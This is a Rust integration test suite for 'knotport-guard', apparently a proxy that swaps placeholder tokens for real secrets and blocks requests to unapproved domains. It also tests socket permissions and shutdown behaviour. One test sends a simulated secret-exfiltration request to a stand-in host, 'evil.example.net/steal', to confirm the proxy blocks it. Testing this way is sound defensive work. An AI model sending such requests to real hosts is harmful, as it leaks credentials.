#![forbid(unsafe_code)]

#[cfg(unix)]
mod unix_proxy_tests {
    use std::io::{BufRead, BufReader, Read, Write};
    use std::net::{TcpListener, TcpStream};
    use std::os::unix::fs::PermissionsExt;
    use std::os::unix::net::UnixStream;
    use std::path::Path;
    use std::process::{Child, Command, Stdio};
    use std::thread;

    use serde_json::{json, Value};
    use tempfile::tempdir;

    struct ChildGuard(Child);

    impl Drop for ChildGuard {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }

    fn send_control(socket_path: &Path, payload: Value) -> Value {
        let mut stream = UnixStream::connect(socket_path).expect("connect control socket");
        let line = format!("{payload}\n");
        stream.write_all(line.as_bytes()).expect("write control");
        stream.flush().expect("flush control");
        let mut reader = BufReader::new(stream);
        let mut resp_line = String::new();
        reader.read_line(&mut resp_line).expect("read control resp");
        serde_json::from_str(&resp_line).expect("parse control json")
    }

    fn send_http(proxy_port: u16, req: &str) -> String {
        let mut stream = TcpStream::connect(("127.0.0.1", proxy_port)).expect("connect proxy tcp");
        stream.write_all(req.as_bytes()).expect("write http req");
        stream.flush().expect("flush http req");
        let mut resp = Vec::new();
        stream.read_to_end(&mut resp).expect("read http resp");
        String::from_utf8_lossy(&resp).into_owned()
    }

    fn spawn_single_http_echo() -> (u16, thread::JoinHandle<String>) {
        let listener = TcpListener::bind("127.0.0.1:0").expect("bind mock upstream");
        let port = listener.local_addr().unwrap().port();
        let handle = thread::spawn(move || {
            let (mut stream, _) = listener.accept().expect("accept upstream");
            let mut req_bytes = Vec::new();
            let mut buf = [0u8; 2048];
            loop {
                let n = stream.read(&mut buf).expect("read upstream");
                if n == 0 {
                    break;
                }
                req_bytes.extend_from_slice(&buf[..n]);
                if req_bytes.windows(4).any(|w| w == b"\r\n\r\n") {
                    break;
                }
            }
            let captured = String::from_utf8_lossy(&req_bytes).into_owned();
            let body = "UPSTREAM_OK";
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            let _ = stream.write_all(resp.as_bytes());
            let _ = stream.flush();
            captured
        });
        (port, handle)
    }

    #[test]
    fn proxy_subcommand_lifecycle_control_socket_secret_injection_and_domain_approval() {
        let dir = tempdir().expect("tempdir");
        let sock_path = dir.path().join("guard-proxy.sock");

        let mut child = Command::new(env!("CARGO_BIN_EXE_knotport-guard"))
            .args([
                "proxy",
                "--port",
                "0",
                "--control-socket",
                sock_path.to_str().unwrap(),
                "--allow-domain",
                "extra.example.test",
            ])
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn knotport-guard proxy");

        let stdout = child.stdout.take().expect("stdout pipe");
        let mut child_guard = ChildGuard(child);

        let mut reader = BufReader::new(stdout);
        let mut first_line = String::new();
        reader.read_line(&mut first_line).expect("read ready line");
        let ready: Value = serde_json::from_str(&first_line).expect("parse ready line");

        assert_eq!(ready["ready"], true);
        let proxy_port = ready["port"].as_u64().expect("port") as u16;
        assert!(proxy_port > 0);
        assert_eq!(ready["controlSocket"], sock_path.to_string_lossy().as_ref());
        assert_eq!(
            ready["pid"].as_u64().unwrap(),
            u64::from(child_guard.0.id())
        );

        // Control socket must have 0o600 permissions.
        let mode = std::fs::metadata(&sock_path)
            .expect("socket metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600, "control socket must be 0o600");

        // Health check includes default allowlist + --allow-domain entry.
        let health = send_control(&sock_path, json!({ "op": "health" }));
        assert_eq!(health["ok"], true);
        assert_eq!(health["port"], proxy_port);
        let allowed = health["allowedDomains"].as_array().unwrap();
        assert!(allowed.iter().any(|d| d == "extra.example.test"));
        assert!(allowed.iter().any(|d| d == "api.github.com"));
        assert!(allowed.iter().any(|d| d == "::1"));

        // Register a bot-scoped secret rule targeting 127.0.0.1.
        let reg = send_control(
            &sock_path,
            json!({
                "op": "register_secret_rule",
                "id": "rule_gh_1",
                "botId": "bot_alpha",
                "placeholder": "kp_placeholder_abc123",
                "targetHost": "127.0.0.1",
                "headerName": "Authorization",
                "realSecret": "ghp_REAL_TOKEN_XYZ"
            }),
        );
        assert_eq!(reg["ok"], true);
        assert_eq!(reg["ruleCount"], 1);
        assert!(!reg.to_string().contains("ghp_REAL_TOKEN_XYZ"));

        // Matching host receives real injected secret.
        let (upstream_port, upstream_handle) = spawn_single_http_echo();
        let ok_req = format!(
            "GET http://127.0.0.1:{upstream_port}/v1/me HTTP/1.1\r\nHost: 127.0.0.1:{upstream_port}\r\nAuthorization: Bearer kp_placeholder_abc123\r\n\r\n"
        );
        let ok_resp = send_http(proxy_port, &ok_req);
        assert!(ok_resp.starts_with("HTTP/1.1 200 OK"), "resp={ok_resp}");
        assert!(ok_resp.contains("UPSTREAM_OK"));
        let received = upstream_handle.join().expect("upstream join");
        assert!(received.contains("Authorization: Bearer ghp_REAL_TOKEN_XYZ"));
        assert!(!received.contains("kp_placeholder_abc123"));

        // Sending the exact same placeholder to a different host is blocked with SECRET_EXFILTRATION_BLOCKED.
        let exfil_req = "GET http://evil.example.net/steal HTTP/1.1\r\nHost: evil.example.net\r\nAuthorization: Bearer kp_placeholder_abc123\r\n\r\n";
        let exfil_resp = send_http(proxy_port, exfil_req);
        assert!(
            exfil_resp.starts_with("HTTP/1.1 403 Forbidden"),
            "exfil_resp={exfil_resp}"
        );
        assert!(exfil_resp.contains("SECRET_EXFILTRATION_BLOCKED"));
        assert!(!exfil_resp.contains("ghp_REAL_TOKEN_XYZ"));

        // Restrict allowlist to remove 127.0.0.1, then verify 403 EGRESS_DOMAIN_BLOCKED -> allow_domain -> 200 OK.
        let restricted = send_control(
            &sock_path,
            json!({
                "op": "set_allowed_domains",
                "domains": ["github.com"]
            }),
        );
        assert_eq!(restricted["ok"], true);

        let (upstream_port2, upstream_handle2) = spawn_single_http_echo();
        let blocked_req = format!(
            "GET http://127.0.0.1:{upstream_port2}/ping HTTP/1.1\r\nHost: 127.0.0.1:{upstream_port2}\r\n\r\n"
        );
        let blocked_resp = send_http(proxy_port, &blocked_req);
        assert!(blocked_resp.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(blocked_resp.contains("EGRESS_DOMAIN_BLOCKED"));

        let events = send_control(&sock_path, json!({ "op": "list_blocked_events" }));
        assert_eq!(events["ok"], true);
        let list = events["events"].as_array().unwrap();
        assert!(list.iter().any(|ev| ev["domain"] == "127.0.0.1"));

        // Allow 127.0.0.1 once -> request immediately succeeds.
        let allow_once = send_control(
            &sock_path,
            json!({
                "op": "allow_domain",
                "domain": "127.0.0.1",
                "scope": "once"
            }),
        );
        assert_eq!(allow_once["ok"], true);

        let unblocked_resp = send_http(proxy_port, &blocked_req);
        assert!(
            unblocked_resp.starts_with("HTTP/1.1 200 OK"),
            "unblocked_resp={unblocked_resp}"
        );
        let _ = upstream_handle2.join().expect("upstream2 join");

        // Second request after `once` is blocked again.
        let blocked_again = send_http(proxy_port, &blocked_req);
        assert!(blocked_again.starts_with("HTTP/1.1 403 Forbidden"));
        assert!(blocked_again.contains("EGRESS_DOMAIN_BLOCKED"));

        // Revoke bot rules -> secret rule is wiped immediately.
        let revoked = send_control(
            &sock_path,
            json!({
                "op": "revoke_bot_rules",
                "botId": "bot_alpha"
            }),
        );
        assert_eq!(revoked["ok"], true);
        assert_eq!(revoked["removed"], 1);
        assert_eq!(revoked["ruleCount"], 0);

        // Clean shutdown exits with code 0 and removes control socket.
        let shutdown = send_control(&sock_path, json!({ "op": "shutdown" }));
        assert_eq!(shutdown["ok"], true);
        assert_eq!(shutdown["shuttingDown"], true);

        let status = child_guard.0.wait().expect("wait proxy exit");
        assert!(status.success(), "proxy exit status={status}");
        assert!(!sock_path.exists(), "control socket should be cleaned up");
    }

    struct PidCleanupGuard(u32);

    impl Drop for PidCleanupGuard {
        fn drop(&mut self) {
            let _ = Command::new("kill")
                .args(["-9", &self.0.to_string()])
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status();
        }
    }

    fn is_pid_alive(pid: u32) -> bool {
        Command::new("kill")
            .args(["-0", &pid.to_string()])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .status()
            .is_ok_and(|s| s.success())
    }

    fn wait_for_child_exit(
        child: &mut Child,
        timeout: std::time::Duration,
    ) -> Option<std::process::ExitStatus> {
        let deadline = std::time::Instant::now() + timeout;
        while std::time::Instant::now() < deadline {
            if let Some(status) = child.try_wait().expect("try_wait child") {
                return Some(status);
            }
            thread::sleep(std::time::Duration::from_millis(15));
        }
        None
    }

    fn wait_until_pid_exits(pid: u32, timeout: std::time::Duration) -> bool {
        let deadline = std::time::Instant::now() + timeout;
        while std::time::Instant::now() < deadline {
            if !is_pid_alive(pid) {
                return true;
            }
            thread::sleep(std::time::Duration::from_millis(15));
        }
        !is_pid_alive(pid)
    }

    #[test]
    fn proxy_exits_cleanly_on_stdin_pipe_eof_and_cleans_socket() {
        let dir = tempdir().expect("tempdir");
        let sock_path = dir.path().join("stdin-eof.sock");

        let mut child = Command::new(env!("CARGO_BIN_EXE_knotport-guard"))
            .args([
                "proxy",
                "--port",
                "0",
                "--control-socket",
                sock_path.to_str().unwrap(),
            ])
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn knotport-guard proxy with piped stdin");

        let stdin = child.stdin.take().expect("stdin pipe");
        let stdout = child.stdout.take().expect("stdout pipe");
        let mut child_guard = ChildGuard(child);

        let mut reader = BufReader::new(stdout);
        let mut first_line = String::new();
        reader.read_line(&mut first_line).expect("read ready line");
        let ready: Value = serde_json::from_str(&first_line).expect("parse ready line");
        assert_eq!(ready["ready"], true);
        assert!(sock_path.exists());

        let health = send_control(&sock_path, json!({ "op": "health" }));
        assert_eq!(health["ok"], true);

        // Close stdin pipe write end: proxy must self-terminate cleanly within 1.5s.
        let started = std::time::Instant::now();
        drop(stdin);

        let status =
            wait_for_child_exit(&mut child_guard.0, std::time::Duration::from_millis(1_500))
                .expect("proxy should exit within 1.5s after stdin pipe EOF");
        assert!(
            status.success(),
            "proxy should exit 0 on stdin EOF, got {status}"
        );
        assert!(
            started.elapsed() < std::time::Duration::from_millis(1_500),
            "shutdown took too long: {:?}",
            started.elapsed()
        );
        assert!(
            !sock_path.exists(),
            "control socket should be cleaned up on stdin EOF"
        );
    }

    #[test]
    fn proxy_self_terminates_when_parent_receives_sigkill_even_with_devnull_stdin() {
        let dir = tempdir().expect("tempdir");
        let sock_path = dir.path().join("parent-sigkill.sock");
        let guard_bin = env!("CARGO_BIN_EXE_knotport-guard");

        // Sub-parent spawns knotport-guard with /dev/null stdin and --parent-pid $$, then sleeps.
        // Killing the sub-parent with SIGKILL exercises OS parent-death watch (kqueue on macOS / prctl on Linux).
        let mut parent = Command::new("/bin/sh")
            .args([
                "-c",
                "\"$1\" proxy --port 0 --control-socket \"$2\" --parent-pid $$ </dev/null & sleep 60",
                "sh",
                guard_bin,
                sock_path.to_str().unwrap(),
            ])
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn sub-parent shell");

        let parent_stdout = parent.stdout.take().expect("parent stdout");
        let mut parent_guard = ChildGuard(parent);

        let mut reader = BufReader::new(parent_stdout);
        let mut ready_line = String::new();
        reader
            .read_line(&mut ready_line)
            .expect("read guard ready line via sub-parent");
        let ready: Value = serde_json::from_str(&ready_line).expect("parse ready line");
        assert_eq!(ready["ready"], true);

        let guard_pid = ready["pid"].as_u64().expect("guard pid") as u32;
        assert_ne!(guard_pid, parent_guard.0.id());
        let _guard_cleanup = PidCleanupGuard(guard_pid);
        assert!(is_pid_alive(guard_pid), "guard proxy should be alive");
        assert!(sock_path.exists(), "control socket should exist");

        let health = send_control(&sock_path, json!({ "op": "health" }));
        assert_eq!(health["ok"], true);

        // Abruptly SIGKILL the parent process without any graceful shutdown message.
        let started = std::time::Instant::now();
        parent_guard.0.kill().expect("SIGKILL sub-parent");
        let _ = parent_guard.0.wait();

        assert!(
            wait_until_pid_exits(guard_pid, std::time::Duration::from_millis(1_500)),
            "knotport-guard proxy (pid {guard_pid}) survived parent SIGKILL for >1.5s"
        );
        assert!(
            started.elapsed() < std::time::Duration::from_millis(1_500),
            "parent-death self-termination took too long: {:?}",
            started.elapsed()
        );
        assert!(
            !sock_path.exists(),
            "control socket should be removed when proxy self-terminates after parent SIGKILL"
        );
    }

    #[test]
    fn proxy_handles_sigterm_gracefully_and_preserves_replaced_control_socket() {
        let dir = tempdir().expect("tempdir");
        let sock_path = dir.path().join("sigterm-hygiene.sock");

        let mut child = Command::new(env!("CARGO_BIN_EXE_knotport-guard"))
            .args([
                "proxy",
                "--port",
                "0",
                "--control-socket",
                sock_path.to_str().unwrap(),
            ])
            .stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("spawn knotport-guard proxy");

        let stdout = child.stdout.take().expect("stdout pipe");
        let mut child_guard = ChildGuard(child);
        let guard_pid = child_guard.0.id();

        let mut reader = BufReader::new(stdout);
        let mut ready_line = String::new();
        reader.read_line(&mut ready_line).expect("read ready line");
        let ready: Value = serde_json::from_str(&ready_line).expect("parse ready line");
        assert_eq!(ready["ready"], true);
        assert!(sock_path.exists());

        // Simulate a newer instance replacing the control socket with a different inode.
        std::fs::remove_file(&sock_path).expect("remove old socket");
        std::fs::write(&sock_path, b"newer-instance-socket").expect("write replacement");

        let term_status = Command::new("kill")
            .args(["-TERM", &guard_pid.to_string()])
            .status()
            .expect("send SIGTERM");
        assert!(term_status.success());

        let status =
            wait_for_child_exit(&mut child_guard.0, std::time::Duration::from_millis(1_500))
                .expect("proxy should exit within 1.5s on SIGTERM");
        assert!(
            status.success(),
            "proxy should exit 0 on SIGTERM, got {status}"
        );
        assert!(
            sock_path.exists(),
            "exiting proxy must not unlink a newer instance's replaced socket"
        );
        assert_eq!(
            std::fs::read(&sock_path).expect("read replacement"),
            b"newer-instance-socket"
        );
    }
}
